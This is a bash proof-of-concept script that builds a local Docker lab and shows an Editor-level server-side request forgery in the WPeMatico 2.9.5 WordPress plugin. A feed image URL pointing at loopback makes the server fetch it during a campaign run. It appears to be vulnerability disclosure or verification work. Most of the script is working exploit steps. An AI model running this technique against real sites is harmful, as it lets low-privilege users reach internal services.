#!/usr/bin/env bash
# WPeMatico 2.9.5 authenticated (Editor+) SSRF via a feed-image URL.
#
# The 2.9.2 fix validated the campaign feed URL.  The 2.9.5 release hardened
# campaign permissions, but the image URLs parsed out of the feed are still
# passed to wpematico_get_contents()/wp_remote_request() without the same
# validate_feed_url() check.  An editor can create a campaign whose feed
# contains <img src="http://127.0.0.1:7099/...jpg">; the WordPress server fetches
# that URL and stores the response as a media attachment.
#
# Usage: bash poc-wpematico-image-ssrf.sh
#
# Requires: Docker Engine + Docker Compose; a local WP-CLI copy at work-wpem/wp
# (the file is included in this workspace; it was copied from an existing
# WordPress container, not downloaded).  The plugin zip is read from
# ../zips/wpematico.2.9.5.zip or downloaded from WordPress.org.
set -euo pipefail

DIR="$(cd "$(dirname "$0")" && pwd)"
WORK="$DIR/work-wpem"
LOGS="$WORK/logs"
PROJECT="wpem-lab"
SITE="http://127.0.0.1"
PORT=7014
PLUGIN_VERSION="2.9.5"
COMPOSE_FILE="$WORK/docker-compose.yml"
WPCLI="$WORK/wp"
ZIP="${1:-$DIR/../zips/wpematico.$PLUGIN_VERSION.zip}"

COMPOSE=(docker compose -p "$PROJECT" -f "$COMPOSE_FILE")

mkdir -p "$LOGS"
if [ ! -x "$WPCLI" ]; then
  echo "missing local WP-CLI copy: $WPCLI" >&2
  exit 2
fi
if [ ! -f "$ZIP" ]; then
  echo "==> downloading WPeMatico $PLUGIN_VERSION from WordPress.org"
  curl -fsSL -o "$ZIP.part" "https://downloads.wordpress.org/plugin/wpematico.$PLUGIN_VERSION.zip"
  mv "$ZIP.part" "$ZIP"
fi

wpcli() { "${COMPOSE[@]}" exec -T wordpress wp "$@" --path=/var/www/html --allow-root </dev/null; }
wpval() {
  local out
  out="$(wpcli "$@" 2>/dev/null || true)"
  printf '%s' "$(printf '%s\n' "$out" | grep -v '^[[:space:]]*$' | tail -n1 | tr -d '\r' || true)"
}

echo "==> 0. Clean previous lab (if any)"
"${COMPOSE[@]}" down -v >/dev/null 2>&1 || true
if ss -ltn 2>/dev/null | awk '{print $4}' | grep -q ":$PORT$"; then
  echo "port $PORT is in use; stop the listener first" >&2
  exit 2
fi

echo "==> 1. Start WordPress + MySQL"
"${COMPOSE[@]}" up -d

for _ in $(seq 1 90); do
  "${COMPOSE[@]}" exec -T db mysqladmin ping -h localhost -uwp -pwp --silent >/dev/null 2>&1 && break
  sleep 2
done
"${COMPOSE[@]}" exec -T db mysqladmin ping -h localhost -uwp -pwp --silent >/dev/null 2>&1 \
  || { echo "MySQL did not become ready" >&2; exit 2; }

for _ in $(seq 1 60); do
  if "${COMPOSE[@]}" exec -T wordpress bash -c 'curl -sf http://127.0.0.1/wp-admin/install.php >/dev/null 2>&1 || true' </dev/null; then break; fi
  sleep 2
done

echo "==> 2. Install WordPress and WP-CLI"
"${COMPOSE[@]}" cp "$WPCLI" wordpress:/usr/local/bin/wp >/dev/null
"${COMPOSE[@]}" exec -T wordpress chmod +x /usr/local/bin/wp </dev/null

for i in 1 2 3 4 5; do
  if wpcli core install --url="$SITE" --title="WPeMatico SSRF Lab" --admin_user=admin \
      --admin_password=adminpass --admin_email=admin@lab.test --skip-email >/dev/null 2>&1; then
    break
  fi
  if [ "$i" -eq 5 ]; then
    echo "WordPress install failed" >&2
    wpcli core install --url="$SITE" --title="WPeMatico SSRF Lab" --admin_user=admin \
      --admin_password=adminpass --admin_email=admin@lab.test --skip-email 2>&1 | tail -8 >&2
    exit 2
  fi
  sleep 4
done

echo "==> 3. Install WPeMatico $PLUGIN_VERSION"
rm -rf "$WORK/unzip"
mkdir -p "$WORK/unzip"
unzip -q "$ZIP" -d "$WORK/unzip"
"${COMPOSE[@]}" cp "$WORK/unzip/wpematico" wordpress:/var/www/html/wp-content/plugins/wpematico >/dev/null
"${COMPOSE[@]}" exec -T wordpress chown -R www-data:www-data /var/www/html/wp-content/plugins/wpematico </dev/null
wpcli plugin activate wpematico >/dev/null 2>&1 || true
ACTIVE_VER="$(wpval plugin get wpematico --field=version)"
[ "$ACTIVE_VER" = "$PLUGIN_VERSION" ] || { echo "active plugin version is '$ACTIVE_VER', expected $PLUGIN_VERSION" >&2; exit 2; }

echo "==> 4. Create an Editor and put the site in the 2.9.5 upgraded-role state"
EDITOR_ID="$(wpcli user create editor editor@lab.test --role=editor --user_pass=editorpass --porcelain 2>/dev/null | tr -d '\r' | tail -n1 || true)"
if ! [[ "$EDITOR_ID" =~ ^[0-9]+$ ]]; then
  EDITOR_ID="$(wpval user get editor --field=ID)"
fi
[[ "$EDITOR_ID" =~ ^[0-9]+$ ]] || { echo "could not create/find editor" >&2; exit 2; }

# A site upgrading from 2.9.4 gets the "editor" role in Campaign Access by
# default (roles_in_use() adds administrator + editor).  A fresh 2.9.5 install
# has campaign_roles unset, so call migrate() to reproduce the upgrade state.
wpcli eval '
  $o = get_option("WPeMatico_Options");
  if (!is_array($o)) { $o = array(); }
  unset($o["campaign_roles"]);
  update_option("WPeMatico_Options", $o);
  if (class_exists("WPeMatico_Capabilities")) { WPeMatico_Capabilities::migrate(); }
  $o = get_option("WPeMatico_Options");
  echo "campaign_roles=" . implode(",", (array) ($o["campaign_roles"] ?? array()));
' >/dev/null

CAPS="$(wpcli eval '
  $u = new WP_User((int) get_user_by("login", "editor")->ID);
  echo "edit_posts=" . (user_can($u, "edit_posts") ? "1" : "0") .
       " edit_wpematico_campaigns=" . (user_can($u, "edit_wpematico_campaigns") ? "1" : "0");
' 2>/dev/null | tr -d '\r' | tail -n1)"
echo "    editor: $CAPS"
[[ "$CAPS" == *"edit_posts=1"* && "$CAPS" == *"edit_wpematico_campaigns=1"* ]] \
  || { echo "editor does not have campaign capabilities" >&2; exit 2; }

echo "==> 5. Start a loopback HTTP listener inside the WordPress container"
cat > "$WORK/ssrf-router.php" <<'PHP'
<?php
file_put_contents('/tmp/ssrf-poc.log', date('c') . ' ' . $_SERVER['REQUEST_URI'] . "\n", FILE_APPEND);
http_response_code(200);
header('Content-Type: image/png');
echo base64_decode('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==');
PHP
"${COMPOSE[@]}" cp "$WORK/ssrf-router.php" wordpress:/tmp/ssrf-poc-router.php >/dev/null
"${COMPOSE[@]}" exec -T wordpress bash -c '
  rm -f /tmp/ssrf-poc.log
  nohup php -S 127.0.0.1:7099 /tmp/ssrf-poc-router.php >/tmp/ssrf-poc-server.log 2>&1 &
  echo $! >/tmp/ssrf-poc-server.pid
  sleep 1
  curl -sS -o /dev/null http://127.0.0.1:7099/health
  rm -f /tmp/ssrf-poc.log
' </dev/null

echo "==> 6. Editor publishes a feed item whose image points at loopback"
POST_ID="$(wpcli post create --post_type=post --post_status=publish --post_title='WPeMatico SSRF feeder' \
  --post_content='<p>feeder</p><img src="http://127.0.0.1:7099/ssrf-probe-poc.jpg">' \
  --user=editor --porcelain 2>/dev/null | tr -d '\r' | tail -n1)"
[[ "$POST_ID" =~ ^[0-9]+$ ]] || { echo "could not create feed post" >&2; exit 2; }
echo "    feed post ID: $POST_ID"

"${COMPOSE[@]}" exec -T wordpress bash -c 'curl -sS http://127.0.0.1/feed/ | grep -q "ssrf-probe-poc.jpg"' </dev/null \
  || { echo "feed does not include the image URL" >&2; exit 2; }

echo "==> 7. Editor creates the campaign"
cat > "$WORK/create-campaign.php" <<'PHP'
<?php
$post_id = wp_insert_post([
    'post_type'   => 'wpematico',
    'post_status' => 'draft',
    'post_title'  => 'SSRF campaign',
    'post_author' => get_current_user_id(),
], true);
if (is_wp_error($post_id)) { fwrite(STDERR, $post_id->get_error_message()); exit(1); }
$data = [
    'ID' => $post_id,
    'campaign_type' => 'feed',
    'campaign_feeds' => ['http://127.0.0.1/feed/'],
    'campaign_posttype' => 'draft',
    'campaign_customposttype' => 'post',
    'campaign_imgcache' => true,
    'campaign_no_setting_img' => true,
    'campaign_featuredimg' => false,
    'campaign_rmfeaturedimg' => false,
    'campaign_attach_img' => true,
    'campaign_nolinkimg' => false,
    'campaign_image_srcset' => false,
    'campaign_attr_images' => false,
    'campaign_customupload' => false,
    'campaign_fifu' => false,
    'campaign_fifu_video' => false,
    'campaign_allowduplicates' => true,
    'campaign_allowduptitle' => true,
    'campaign_allowduphash' => true,
    'campaign_jumpduplicates' => false,
    'campaign_no_setting_duplicate' => true,
    'campaign_max' => 1,
    'campaign_feed_order_date' => false,
    'campaign_feeddate' => false,
    'campaign_enable_convert_utf8' => false,
    'campaign_striphtml' => false,
    'campaign_get_excerpt' => false,
    'campaign_enable_template' => false,
    'campaign_template' => '',
    'campaign_categories' => [],
    'campaign_tags' => '',
    'campaign_author' => get_current_user_id(),
];
update_post_meta($post_id, 'campaign_data', $data);
echo $post_id;
PHP
"${COMPOSE[@]}" cp "$WORK/create-campaign.php" wordpress:/tmp/create-campaign.php >/dev/null
CAMPAIGN_ID="$(wpcli eval-file /tmp/create-campaign.php --user=editor 2>/dev/null | tr -d '\r' | tail -n1)"
[[ "$CAMPAIGN_ID" =~ ^[0-9]+$ ]] || { echo "could not create campaign" >&2; exit 2; }
echo "    campaign ID: $CAMPAIGN_ID (author editor, capability check follows)"

cat > "$WORK/check-cap.php" <<PHP
<?php
\$u = new WP_User((int) get_user_by('login', 'editor')->ID);
echo 'edit_post_campaign=' . (user_can(\$u, 'edit_post', $CAMPAIGN_ID) ? '1' : '0') . "\n";
PHP
"${COMPOSE[@]}" cp "$WORK/check-cap.php" wordpress:/tmp/check-cap.php >/dev/null
CAP_CHECK="$(wpcli eval-file /tmp/check-cap.php --user=editor 2>/dev/null | tr -d '\r' | tail -n1 || true)"
echo "    $CAP_CHECK"

echo "==> 8. Editor runs the campaign through RunNowX (nonce + edit_post capability check)"
cat > "$WORK/run-campaign.php" <<PHP
<?php
wp_set_current_user((int) get_user_by('login', 'editor')->ID);
\$_POST['campaign_ID'] = $CAMPAIGN_ID;
\$_POST['nonce'] = wp_create_nonce('wpematico-run-now-nonce');
require_once WP_PLUGIN_DIR . '/wpematico/includes/campaign_edit_functions.php';
require_once WP_PLUGIN_DIR . '/wpematico/includes/campaign_edit.php';
\$c = new WPeMatico_Campaign_edit();
\$c->RunNowX();
PHP
"${COMPOSE[@]}" cp "$WORK/run-campaign.php" wordpress:/tmp/run-campaign.php >/dev/null
wpcli eval-file /tmp/run-campaign.php --user=editor > "$LOGS/run-2.9.5-editor.log" 2>&1 || true

sleep 2
"${COMPOSE[@]}" exec -T wordpress cat /tmp/ssrf-poc.log > "$LOGS/ssrf-loopback-2.9.5-editor.log" 2>/dev/null || true

echo "==> 9. Verdict"
if grep -Fq '/ssrf-probe-poc.jpg' "$LOGS/ssrf-loopback-2.9.5-editor.log"; then
  echo "CONFIRMED: an Editor-level user made the WordPress server fetch a loopback URL:"
  grep -F '/ssrf-probe-poc.jpg' "$LOGS/ssrf-loopback-2.9.5-editor.log" | tail -3
  echo "The campaign log shows the image fetch:"
  grep -o 'Uploading media[^<]*' "$LOGS/run-2.9.5-editor.log" | tail -2 || true
  echo "Evidence saved under: $LOGS"
  echo "Lab left running at http://127.0.0.1:$PORT (WordPress site URL is $SITE)"
  echo "Stop it with: docker compose -p $PROJECT -f $COMPOSE_FILE down -v"
  exit 0
fi

echo "NOT CONFIRMED: no loopback request observed" >&2
echo "--- run log tail ---" >&2
tail -20 "$LOGS/run-2.9.5-editor.log" >&2 || true
echo "--- listener log ---" >&2
cat "$LOGS/ssrf-loopback-2.9.5-editor.log" >&2 || true
exit 1
